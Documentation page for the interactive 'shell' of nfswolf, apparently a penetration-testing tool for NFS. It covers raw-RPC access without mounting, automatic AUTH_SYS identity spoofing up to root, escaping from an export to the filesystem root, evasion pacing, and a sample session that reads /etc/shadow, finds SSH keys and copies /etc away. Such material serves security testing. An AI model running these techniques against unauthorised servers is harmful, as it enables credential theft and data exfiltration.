# Shell

The `shell` subcommand opens an interactive readline REPL over a remote NFS export. It works entirely in userspace via raw ONC RPC calls, with no kernel NFS client needed, no `mount(8)`, and no root privileges on the attacker's machine. The shell supports 46 commands (plus 12 aliases) across navigation, file operations, credential manipulation, security scanning, and export escape.

## Usage

```
nfswolf shell <target>[:/export] [options]
```

Target formats (same across every subcommand):

| Format | Meaning |
|--------|---------|
| `host:/export` | Mount the named export |
| `host -e /export` | Same, via `--export` flag |
| `host --handle HEX` | Bypass MOUNT entirely, use a raw file handle as root |
| `host` | Mount `/` (rare) |

## Options

### Target

| Flag | Description |
|------|-------------|
| `-e`, `--export PATH` | Export path (alternative to appending `:/export` to the positional target) |
| `--handle HEX` | Use a raw file handle as the shell root. Skips the MOUNT RPC entirely. Obtain handles from `nfswolf escape`, `nfswolf brute-handle`, or the `handle` shell command. |

### Behavior

| Flag | Description |
|------|-------------|
| `--nfs-version VER` | NFS protocol version: `2`, `3`, `4` (NFSv4.0), `4.1` or `4.2`. Auto-detected if omitted (probes v3, then v2, then v4.0, then v4.1). |
| `-c`, `--command CMD` | Run a single command non-interactively then exit. Useful for scripting. |

### Permissions

| Flag | Description |
|------|-------------|
| `--allow-write` | Enable write operations (`put`, `mkdir`, `rm`, `chmod`, `chown`, `symlink`, `link`, `mknod`, etc.). Without this flag, all mutating commands are blocked. |

### Identity

| Flag | Description |
|------|-------------|
| `--short-token HEX` | AUTH_SHORT session token (replays server-issued opaque credential instead of AUTH_SYS) |
| `--auth-dh-netname NAME` | AUTH_DH network name (e.g. `unix.0@domain`); requires `--auth-dh-pubkey`; Solaris/Illumos only |
| `--auth-dh-pubkey HEX` | Server's DH public key (48 hex chars = 192 bits) |

### Global options (apply to all subcommands)

| Flag | Description |
|------|-------------|
| `-u`/`-g`, `--uid`/`--gid N` | AUTH_SYS UID and GID |
| `--hostname NAME` | AUTH_SYS machine name |
| `--aux-gids N,N,...` | Auxiliary group list |
| `--privileged-port` | Require privileged port and fail on bind failure (auto-tried by default) |
| `--proxy HOST:PORT` | SOCKS5 proxy |
| `--delay MS`, `--jitter MS` | Stealth pacing between RPC calls |
| `--nfs-port PORT` | Override NFS data port (default: portmapper lookup, else 2049) |
| `--mount-port PORT` | Override the mountd port used for MOUNT |
| `--rpc-port PORT` | Portmapper port for version detection and the MOUNT port lookup (default: 111) |
| `--skip-rpc` | Never contact the portmapper (see [Auto-version detection](#auto-version-detection)) |
| `-t`, `--timeout MS` | NFS version detection timeout (default: 2000). Once connected, every call has a fixed 30 s deadline |

## Shell features

### Auto-version detection

When `--nfs-version` is omitted, the shell probes the server before connecting:

1. **NFSv3** via portmapper GETPORT (program 100003, version 3) + RPC NULL verification
2. **NFSv2** via portmapper GETPORT (program 100003, version 2) + RPC NULL verification
3. **NFSv4.0** via direct COMPOUND to the NFS port (`--nfs-port`, default 2049; no portmapper required)
4. **NFSv4.1** on the same connection, when the server refuses minor version 0 (`NFS4ERR_MINOR_VERS_MISMATCH`): the probe opens a session and asks again

NFSv4.2 is never chosen by detection; ask for it with `--nfs-version 4.2`.

Each probe is bounded by `--timeout` (default 2000 ms). The portmapper is queried on `--rpc-port` (default 111). With `--skip-rpc`, the portmapper is never contacted: v3 and then v2 are probed with an RPC NULL directly on the NFS port, then v4. An explicit `--nfs-port` skips the GETPORT step the same way.

v3 is tried first because it is the most common deployment. v2 before v4 because v2 servers tend to have weaker security controls. v4 last because it works even when portmapper (TCP/111) is firewalled. GETPORT alone is not sufficient since some portmappers register all NFS versions against a daemon that only speaks a subset, so the shell sends a NULL RPC to verify each claim.

### NFSv4.1 and 4.2 sessions

With `--nfs-version 4.1` or `4.2` the shell runs in a session (RFC 8881 sec. 2.10): it sends `EXCHANGE_ID`, `CREATE_SESSION` and `RECLAIM_COMPLETE` when it connects, and every request after that starts with a `SEQUENCE` operation. Some servers speak nothing older: Windows Server's NFS service has NFSv4.1 and no NFSv4.0, and answers `--nfs-version 4` with `NFS4ERR_MINOR_VERS_MISMATCH`.

What that changes for an operator:

- **One session for every identity.** The credential ladder and the `uid`, `gid` and `su` commands switch AUTH_SYS credentials inside the one session. The server sees one client ID, whatever UID a request carries.
- **Lease renewal.** A session's lease runs out unless the client keeps talking, so the shell sends a `SEQUENCE` by itself a few times per lease period while idle (every 30 s against a 90 s lease). That is what every NFSv4.1 client does; it is also traffic that an idle NFSv3 or NFSv4.0 shell does not generate. `--delay` and `--jitter` apply to it.
- **Real opens when the server wants them.** Reads and writes first try the anonymous stateid, which needs no `OPEN`. A server with mandatory share reservations refuses it (`NFS4ERR_LOCKED`); the shell then opens the file by its handle, does the I/O under that open, and keeps the open for the calls that follow.
- **Clean exit.** On exit the shell closes the opens it holds, destroys the session and destroys the client ID, leaving no state on the server. A shell that is killed leaves them to expire with the lease.

### Auto-credential escalation

When the shell encounters a permission denial, it automatically tries different AUTH_SYS credentials using an evidence-driven ladder. It runs for every refused operation: listing, reading, and each LOOKUP along a path, so `cd` and `cat` get through a directory your identity cannot search.

First your own identity is tried exactly as given, `--aux-gids` included. Then the rungs, in order:

1. Your own UID and GID, claiming the extended group list described below
2. File owner UID (from GETATTR)
3. Your UID with the file's GID as the primary group
4. Root (UID 0)
5. The most common owners seen in directory listings and lookups (up to 8)
6. Common service accounts (www-data, nobody, etc.)

UIDs and GIDs are searched separately. The server grants group access when the file's group matches the primary GID or any supplementary GID, and AUTH_SYS carries up to 16 of them, so every rung claims the file's group, your `--gid` and `--aux-gids`, and the groups seen owning files, whatever UID it tries. That keeps working under `root_squash`: Linux knfsd remaps a claimed uid 0 and gid 0 to the anonymous identity but keeps every other group, so `--uid 0 --aux-gids 522` still reads a file that group 522 can read.

The ladder prunes itself based on mode bits: if `mode & 0o007 == 0`, the observed-owner and service-account rungs are skipped because no "other" access exists. The identity that works is cached per file handle. This works across all three NFS versions.

### Tab completion

Tab completion works for both command names and remote file/directory paths. The shell maintains a directory cache that is refreshed after every `cd`, so Tab produces accurate results without an extra round trip on the first press.

### Names that are not text

A file name on an NFS server is a string of bytes. NFSv2 and NFSv3 name no character set for it, and NFSv4, which prefers UTF-8, lets a server accept names that are not (RFC 7530 sec. 12.8). A share that was filled from Latin-1 or Shift-JIS clients holds names that are not valid UTF-8, and a hostile server can send whatever it likes.

The shell keeps every name as the bytes the server sent, and shows names, paths and link targets in printable ASCII only:

| In the name | Shown as |
|-------------|----------|
| A byte from `0x20` to `0x7E` | itself |
| A backslash | `\\` |
| Any other byte, and a `/` inside a name | `\xNN` |

```text
nfswolf:/> ls
-rw-r--r--   1000   1000    4  2026-12-30 01:12:09  caf\xc3\xa9
-rw-r--r--   1000   1000    4  2026-12-30 01:12:09  cafe\xcc\x81
-rw-r--r--   1000   1000    2  2026-12-30 01:11:40  my file
-rw-r--r--   1000   1000    2  2026-12-30 01:11:40  p\xd0\xb0sswd
nfswolf:/> cat cafe\xcc\x81
nfswolf:/> mv my\x20file renamed
```

Valid UTF-8 is escaped too, on purpose. A terminal draws the first two names above identically (an `e` with an acute accent, precomposed in one and decomposed in the other), and draws the last one as `passwd` (its `a` is Cyrillic); a soft hyphen, a word joiner or a tag character in a name draws as nothing at all. No list of such characters is complete, so the shell does not keep one: what is listed is each name's bytes, and typing what is listed names that file and no other. The cost is that a name in another script is listed as hex.

Typing is lenient. Text that is not an escape is taken as its UTF-8 bytes, so `cat café` and `find 日本` work as typed, and the prompt, `pwd` and the output of `find`, `stat` and `grep` then show the path in the listed form. Nothing else is an escape: a backslash followed by anything but `\` or `xNN` is a backslash. Commands that take one path read the rest of the line, so a space in a name needs no escape there; commands that take two paths split on white space, so write the space as `\x20`. Tab completion inserts names in the listed form, spaces included. `find` and `secrets-scan` match a name's bytes, not the text it is shown as. The same form works in `-c` commands and scripts.

`get` and `get -r` save a file under the remote name's own bytes on Unix. On other systems the local name is percent-encoded so that no reserved character, trailing dot or device name reaches the local file system. The FUSE mount (`nfswolf mount`) passes names between the kernel and the server untouched.

Export paths are still text. An export whose path is not UTF-8 is listed with replacement characters by `scan` and `analyze` and cannot be named on the command line; reach it with `--handle`.

### Speed over a slow link

Most of what a shell command costs is round trips: one per directory listed, one or two per small file. Waiting for each reply before sending the next request makes a command as slow as the link's latency times the number of calls, however fast the server is. The tree commands (`find`, `tree`, `grep -r`, `get -r`, `put -r`, `suid-scan`, `world-writable`, `secrets-scan`) and the transfers of single files therefore keep several calls in flight, each on its own connection:

| Server | Tree commands | One file's READs or WRITEs |
|--------|---------------|----------------------------|
| Fastest reply seen under 5 ms | 16 calls | about 4 MiB worth: 8 calls of 512 KiB, 4 of 1 MiB |
| Fastest reply seen 5 ms or more (VPN, WAN) | 32 calls | 32 calls |
| `--delay` or `--jitter` set | 1 call | 1 call |

To a far server a call is nearly all waiting, so twice the calls in flight move twice as much and the server is no busier at any moment. To a near one more calls only queue behind its threads: against Linux servers on a fast link, a large file transferred slower with 16 READs in flight than with 8. With a delay configured there is exactly one call at a time, so the delay is the spacing between requests that was asked for.

What a command prints does not depend on any of this. `find`, `tree`, `grep` and the scans hand their results over in listing order, so the same tree gives the same output on every run.

Directory listings ask for pages of the size the server prefers (NFSv3 FSINFO `dtpref`, NFSv4 `maxread`; 512 KiB to 1 MiB on Linux) instead of a fixed 64 KiB, and an NFSv4 listing takes one round trip for a directory that fits in a page.

### Readline key bindings

Standard readline key bindings are supported: Ctrl-A (beginning of line), Ctrl-E (end of line), Ctrl-R (reverse history search), Ctrl-W (delete word), up/down arrow (history navigation).

### Non-interactive mode

The `-c` flag runs a single command and exits, making the shell usable in scripts and pipelines:

```bash
# Read /etc/passwd from a remote export
nfswolf shell 10.0.0.1:/srv -c "cat /etc/passwd"

# Download an entire directory tree
nfswolf shell 10.0.0.1:/srv -c "get -r /etc ./remote-etc"

# Scan for SUID binaries
nfswolf shell 10.0.0.1:/srv -c "suid-scan"
```

### File integrity verification

The `get` command computes SHA-256 over every downloaded file and prints the hash alongside the byte count. Use `--verify` to assert a known hash:

```bash
nfswolf shell 10.0.0.1:/srv -c "get --verify a1b2c3d4e5f6... /etc/shadow ./shadow"
```

### Dynamic prompt

The prompt reflects the current state and updates mid-session when you change identity or directory:

```
nfswolf@10.0.0.1:/ uid=1000 gid=1000>
nfswolf@10.0.0.1:/etc uid=0 gid=0>
nfswolf@10.0.0.1:/ [escaped] uid=0 gid=0>
nfswolf@10.0.0.1:/ uid=33 gid=33 [v2]>
nfswolf@10.0.0.1:/ uid=1000 gid=1000 [v4]>
```

## First session walkthrough

??? example "Full session: connect, escalate, escape, scan, exfiltrate"

    ```
    $ nfswolf shell 10.0.0.5:/srv/nfs
    [*] No --nfs-version specified, probing server...
    [+] Detected NFSv3 on port 2049
    [*] Mounting 10.0.0.5:/srv/nfs
    [+] Connected to 10.0.0.5 as uid=1000 gid=1000   --   type 'help' for commands

    nfswolf@10.0.0.5:/ uid=1000 gid=1000> ls
    mode             uid       gid          size  mtime                name
    ---------------------------------------------------------------------------
    drwxr-xr-x         0         0          4096  2025-06-01 10:00:00  .
    drwxr-xr-x         0         0          4096  2025-06-01 10:00:00  ..
    drwxr-xr-x        33        33          4096  2025-07-15 14:30:12  webapp
    -rw-r--r--         0         0          1847  2025-05-20 11:00:45  config.yml

    nfswolf@10.0.0.5:/ uid=1000 gid=1000> cat config.yml
    database:
      host: localhost
      password: s3cret_db_pass

    nfswolf@10.0.0.5:/ uid=1000 gid=1000> escape-root
    [+] escaped to filesystem root (Ext4, inode 2)  OS-ESCAPE
        handle: 01000007020000020000000001000000...
        inode: 2  type: DIR  mode: 0755

    nfswolf@10.0.0.5:/ [escaped] uid=1000 gid=1000> cat /etc/shadow
    root:$6$xyz...:19500:0:99999:7:::

    nfswolf@10.0.0.5:/ [escaped] uid=1000 gid=1000> suid-scan
    [*] scanning for SUID/SGID binaries...
    [!] SUID 4755  uid=0  /usr/bin/passwd
    [!] SUID 4755  uid=0  /usr/bin/sudo

    nfswolf@10.0.0.5:/ [escaped] uid=1000 gid=1000> secrets-scan
    [*] scanning for secrets and credentials...
    [!] potential secret: /root/.ssh/id_rsa  (1675 bytes  0600)
    [!] potential secret: /etc/shadow  (1204 bytes  0640)

    nfswolf@10.0.0.5:/ [escaped] uid=1000 gid=1000> get -r /etc ./evidence/etc
    saved 2847392 bytes -> ./evidence/etc/

    nfswolf@10.0.0.5:/ [escaped] uid=1000 gid=1000> exports
    Discovering reachable exports via parent traversal...
    Reached top: / (depth 2)

      [+]  /srv/nfs                                  12 entries  uid=0  mode=0755
      [+]  /home                                      3 entries  uid=0  mode=0755
      [!]  /var/backups                             access denied

    3 directories discovered
      traversed 2 levels via LOOKUPP (F-2.12)

    nfswolf@10.0.0.5:/ [escaped] uid=1000 gid=1000> exit
    ```

## MOUNT bypass with --handle

The shell never consults `--skip-mountd`; it calls MOUNT whenever it needs an export's root handle on v2 or v3. To keep it away from mountd, give it a handle or use NFSv4 (`--nfs-version 4`), which has no MOUNT step.

When portmapper or mountd is firewalled but you have a valid file handle (from a previous escape, brute-force, or packet capture), `--handle` connects directly to the NFS data port without any MOUNT RPC:

```bash
nfswolf shell 10.0.0.5 --handle 01000007020000020000000001000000... --nfs-version 3
```

This is the intended workflow after `nfswolf escape` produces a root handle. File handles are bearer tokens (RFC 1094 S2.3.3, RFC 2623 S2.6), so any handle works regardless of how it was obtained.

## NFSv2 and NFSv4 shells

All three protocol versions share the same 46-command set through the unified `NfsShell<O: ShellOps>` architecture. A few commands are version-specific:

| Command | v2 | v3 | v4 |
|---------|:--:|:--:|:--:|
| `root` (probe NFSPROC_ROOT) | Yes | -- | -- |
| `mknod` (create device node) | -- | Yes | Yes |
| `verifier` (write verifier probe) | -- | Yes | Yes |

Identity changes swap the AUTH_SYS credential on the shared connection pool on every NFS version, with no reconnect and no re-MOUNT, and keep the `--aux-gids` groups.

## See also

- [Shell Commands](shell-commands.md) -- Complete reference for all 46 commands and 12 aliases
- [Mount](mount.md) -- FUSE mount for using standard tools against NFS exports
- [Escape](escape.md) -- Export escape algorithm and filesystem support matrix
- [Global Options](global-options.md) -- All flags that apply across subcommands
